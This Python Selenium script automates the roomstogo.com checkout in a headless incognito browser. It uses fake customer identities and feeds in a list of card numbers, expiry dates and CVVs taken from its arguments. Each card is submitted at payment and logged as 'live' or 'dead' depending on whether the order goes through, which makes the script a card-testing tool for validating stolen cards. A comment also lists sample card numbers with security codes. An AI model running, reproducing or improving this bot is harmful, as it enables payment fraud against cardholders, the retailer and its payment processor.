import selenium
import random
import string
import time
from selenium import webdriver
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver import ActionChains
from selenium.webdriver.support.select import Select
from selenium.webdriver.common.keys import Keys
from selenium.common.exceptions import NoSuchElementException
from random import seed
from faker import Faker
from random import randint
from time import sleep
from captche import estadocc
from captche import updatecc
import sys, json, time

global data
num=0
cont=0

fake = Faker(['en-US', 'en_US', 'en_US', 'en-US'])
first_name=fake.first_name()
last_name=fake.last_name()
city=fake.city()
street_address=fake.street_address()
state=fake.state()
zipcode=fake.zipcode()
phone_number=fake.phone_number()
correo=fake.email()

def iselementpresent_css(driver,by):
    try:
        sleep(1)
        driver.find_element_by_css_selector(by);
        return True
    except NoSuchElementException:
        return False

def iselementpresent_id(driver,by):
    try:
        sleep(1)
        driver.find_element_by_id(by)
        return True
    except NoSuchElementException:
        return False

def elementdisplayed(driver,elemet):
    if driver.find_element_by_xpath(elemet).is_displayed():
        return True
    else:
        return False
def elementdisplayed_css(driver,elemet):
    if driver.find_element_by_css_selector(elemet).is_displayed():
        return True
    else:
        return False

def click_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).click()
def click_id(driver,elemet):
    driver.find_element_by_id(elemet).click()

def submit_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).submit()

def send_keys_xpath(driver,elemt,keys):
    driver.find_element_by_xpath(elemt).send_keys(keys)

def send_keys_name(driver,elemt,keys):
    driver.find_element_by_name(elemt).send_keys(keys)

def send_keys_ccs(driver,elemt,keys):
    driver.find_element_by_css_selector(elemt).send_keys(keys)

def send_keys_id(driver,elemt,keys):
    driver.find_element_by_id(elemt).send_keys(keys)

def get_random_string(length):
    letters = string.ascii_lowercase
    result_str = ''.join(random.choice(letters) for i in range(length))
    return result_str

def randomnumber(inicio,fin):
    
    for _ in range(fin):
        value = randint(inicio, fin)
        return value

def iselementpresent(driver,by):
    try:
        sleep(1)
        driver.find_element_by_xpath(by)
        return True
    except NoSuchElementException:
        return False

def iselementpresent_name(driver,by):
    try:
        sleep(1)
        driver.find_element_by_name(by)
        return True
    except NoSuchElementException:
        return False


def tiempoelemento(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent(driver,by):
                if driver.find_element_by_xpath(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_css(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_css(driver,by):
                if driver.find_element_by_css_selector(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False


def tiempoelemento_id(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_id(driver,by):
                if driver.find_element_by_id(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def restart(driver):
     global cont
     cont=1
     driver.close()
     driver.quit()
     sleep(1)
     load()

def sum():
    global num
    global cont
    num+=1
    cont+=1

    

def load():
    print(data[num])

    contcc=0
    while contcc==0:

        resp=estadocc(data[num])
        print(resp)
        if(resp==False):
            sumNum()
        else:
            contcc=1

    if num>=len(data):
        sys.exit(1)

    options = webdriver.ChromeOptions()
    options.add_argument("--window-size=1920,1080")
    options.add_argument("--blink-settings=imagesEnabled=false")
    options.add_argument("--incognito")
    options.set_headless()
    driver = webdriver.Chrome(options=options)
    driver.get("https://www.roomstogo.com/furniture/free-shipping/kids-decor")
    sleep(2)
   
    clave=get_random_string(10)

    try:

        if iselementpresent(driver,"/html/body/h1"):
            if(elementdisplayed(driver,"/html/body/h1")):
                restart(driver)
        
        if tiempoelemento_id(driver,"aisSort"):
            selectOrden = Select(driver.find_element_by_id("aisSort"))
            selectOrden.select_by_index(1)
            sleep(0.5)
        else:
            restart(driver)
        
        producto=str(randomnumber(1,20))

        if iselementpresent(driver,"//*[@id='productResultsWrapper']/div/div/div[" + producto + "]/div/div/a"):
            href = driver.find_element_by_xpath("//*[@id='productResultsWrapper']/div/div/div[" + str(producto) + "]/div/div/a").get_attribute("href")
            sleep(0.3)
            driver.get(href)
            sleep(0.3)
        else:
            restart(driver)

        if tiempoelemento(driver,"//*[@id='content']/div[1]/div[2]/div/div/div[2]/div[3]/div/div[3]/div/div/div[2]/div/div[2]/div/button"):
            click_xpath(driver,"//*[@id='content']/div[1]/div[2]/div/div/div[2]/div[3]/div/div[3]/div/div/div[2]/div/div[2]/div/button")
            sleep(1)
            driver.get("https://www.roomstogo.com/cart")
            sleep(1)
        else:
            restart(driver)
        
        if iselementpresent(driver,"//*[@id='content']/div/div/div[1]/div[2]/div[2]/div[2]/div/span/a"):
            click_xpath(driver,"//*[@id='content']/div/div/div[1]/div[2]/div[2]/div[2]/div/span/a")
            sleep(1)
        else:
            restart(driver)
        
        if tiempoelemento_id(driver,"firstName"):
            send_keys_id(driver,"firstName",first_name)
            send_keys_id(driver,"lastName",last_name)
            send_keys_id(driver,"phone","3053727922")
            send_keys_id(driver,"altPhone","8005621465")
            send_keys_id(driver,"email",correo)
            send_keys_id(driver,"address","street "+ str(randomnumber(1,9)))
            sleep(1)
            if(tiempoelemento(driver,"//*[@id='addsug0']")):
                click_xpath(driver,"//*[@id='addsug0']")
                sleep(1)
                if(iselementpresent(driver,"//*[@id='shipping']/div/div[2]/div/button")):
                    click_xpath(driver,"//*[@id='shipping']/div/div[2]/div/button")
                    sleep(2)
                sleep(0.5)
                if(iselementpresent(driver,"//*[@id='delivery']/div/div[2]/div[2]/button")):
                    click_xpath(driver,"//*[@id='delivery']/div/div[2]/div[2]/button")
                    sleep(2)
                else:
                    restart(driver)
                sleep(0.5)
                if(tiempoelemento(driver,"/html/body/div[2]/div[1]/div/div[2]/section/div[2]/div[1]/div[3]/div/div[2]/div/div/div[3]/div/div[2]/div/div/div[3]/div[1]/div/iframe")):
                    pagar(driver)
                else:
                    restart(driver)
            else:
                restart(driver)



    except Exception as ex:
        print(str(ex))
        restart(driver)


def sumNum():
    global num
    num+=1

def pagar(driver):
    try:
       print(data[num])
       contcc=0
       while contcc==0:
           resp=estadocc(data[num])
           if(resp==False):
               sumNum()
           else:
               contcc=1
       if(num>=len(data)):
           sys.exit(1)
       if num<len(data):
           if cont<3:
               datos = data[num].split('|')
               cc=datos[0]
               mes=datos[1]
               anio=datos[2]
               ccv=datos[3]
               driver.refresh()
               sleep(3)
                                        
               if(tiempoelemento(driver,"/html/body/div[2]/div[1]/div/div[2]/section/div[2]/div[1]/div[3]/div/div[2]/div/div/div[3]/div/div[2]/div/div/div[3]/div[1]/div/iframe")):
                   driver.switch_to.frame(driver.find_element_by_xpath("/html/body/div[2]/div[1]/div/div[2]/section/div[2]/div[1]/div[3]/div/div[2]/div/div/div[3]/div/div[2]/div/div/div[3]/div[1]/div/iframe"))
                   sleep(1)
                   if(iselementpresent_name(driver,"credit-card-number")):
                       send_keys_name(driver,"credit-card-number",cc)
                       sleep(1)
                       driver.switch_to.parent_frame()
                       sleep(1)
                   else:
                        driver.switch_to.parent_frame()
                        sleep(1)
                        click_xpath(driver,"/html/body/div[2]/div[1]/div/div[2]/div/section/div[2]/div[1]/div[3]/div/div[2]/div/div/div[3]/div/div[2]/div/div/div[3]/div[1]/div/iframe")
                        sleep(1)
                        inputcc = driver.switch_to_active_element()

                        for a in range(0,len(cc)):
                            inputcc.send_keys(str(cc[a]))
                            sleep(0.3)
                        sleep(0.5)
                

                   selectmes = Select(driver.find_element_by_id("cardExpirationMonth"))
                   selectmes.select_by_value(mes)
                   sleep(1)

                   selectanio = Select(driver.find_element_by_id("cardExpirationYear"))
                   selectanio.select_by_value(anio)
                   sleep(2)

                   click_id(driver,"submit-card-btn")
                   sleep(1)

                   if(iselementpresent(driver,"//*[@id='panel1']/div/div[2]/div/div/div[2]")):
                       if(elementdisplayed(driver,"//*[@id='panel1']/div/div[2]/div/div/div[2]")):
                           driver.refresh()
                           sleep(500)
                           pagar(driver)
                   if(tiempoelemento(driver,"//*[@id='review']/div/div[2]/div/button")):
                       click_xpath(driver,"//*[@id='review']/div/div[2]/form/div/label/span[1]")
                       sleep(0.5)
                       click_xpath(driver,"//*[@id='review']/div/div[2]/div/button")
                       sleep(1)
                   else:
                       restart(driver)
               else:
                   restart(driver)

               sleep(2)

               if confirmar(driver):
                   updatecc(data[num],"live")
                   print("live "+str(data[num]))
                   sum()
                   restart(driver)
               else:
                   updatecc(data[num],"dead")
                   print("dead "+str(data[num]))
                   sum()
                   pagar(driver)
                   
           else:
               restart(driver)
       else:
           sys.exit(1)

    except Exception as ex:
        print(str(ex))
        restart(driver)


def confirmar(driver):
    estado = ""
    resp = False
    tiempo = 0

    while estado=="":
        if tiempo<30:
            if iselementpresent(driver,"/html/body/div[5]/div/div/div/div/div/span"):
                if elementdisplayed(driver,"/html/body/div[5]/div/div/div/div/div/span"):
                    if driver.find_element_by_xpath("/html/body/div[5]/div/div/div/div/div/span").text != "" :
                        estado = "dead"

            if iselementpresent(driver,"/html/body/div[3]/div/div/div/div/div/span"):
                if elementdisplayed(driver,"/html/body/div[3]/div/div/div/div/div/span"):
                    if driver.find_element_by_xpath("/html/body/div[3]/div/div/div/div/div/span").text != "" :
                        estado = "dead"

            if iselementpresent(driver,"//*[@id='content']/div/div/div[1]/div/div[1]/div[1]/h1"):
                if elementdisplayed(driver,"//*[@id='content']/div/div/div[1]/div/div[1]/div[1]/h1"):
                    if driver.find_element_by_xpath("//*[@id='content']/div/div/div[1]/div/div[1]/div[1]/h1").text == "CONGRATULATIONS!" :
                        estado = "live"    
        else:
            estado = "error"
        tiempo=tiempo+1

    if estado=="dead":
        driver.get("https://www.roomstogo.com/checkout")
        sleep(0.5)
        if(tiempoelemento(driver,"//*[@id='payment']/div/div[1]/button")):
            driver.execute_script("document.querySelector('#payment > div > div.checkout-step-header__SectionHeader-sc-1tr7liy-0.gsanNR > button').click();")
            sleep(2)
            driver.execute_script("document.querySelector('#panel1 > div > div:nth-child(2) > div > button').click();")
            sleep(2)
        else:
            restart(driver)
        sleep(1)
        return False
        
    if estado=="live":
        return True

    if estado=="error":
        restart(driver)
        return False



try:
    data = (sys.argv[1])
    #data="[ 5154515271944860|08|2022|209 , 5154515271946428|08|2022|350 , 5154515271944118|08|2022|885 ]"
   

except:
    print ('ERROR')
    sys.exit(1)
data= (data.replace("[",""))
data= (data.replace("]",""))
data= (data.replace(" ",""))

data=data.split(",")


load()









